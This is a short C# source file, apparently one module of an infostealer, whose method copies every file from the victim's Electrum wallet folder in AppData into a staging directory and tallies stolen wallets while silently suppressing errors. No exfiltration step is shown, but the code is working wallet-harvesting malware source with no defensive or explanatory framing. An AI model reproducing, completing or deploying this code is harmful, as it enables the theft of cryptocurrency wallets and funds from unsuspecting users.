using System.IO;

namespace SHARP
{
    class Electrum
    {
        public static string ElectrumDir = "\\Wallets\\Electrum\\";
        public static void EleStr(string directorypath) 
        {
            try
            {
                foreach (FileInfo file in new DirectoryInfo(Help.AppData + "\\Electrum\\wallets").GetFiles())
                {
                    Directory.CreateDirectory(directorypath + ElectrumDir);
                    file.CopyTo(directorypath + ElectrumDir + file.Name);
                }
                Counting.electrum++;
                Counting.Wallets++;
            }
            catch { return; }
        }
    }
}
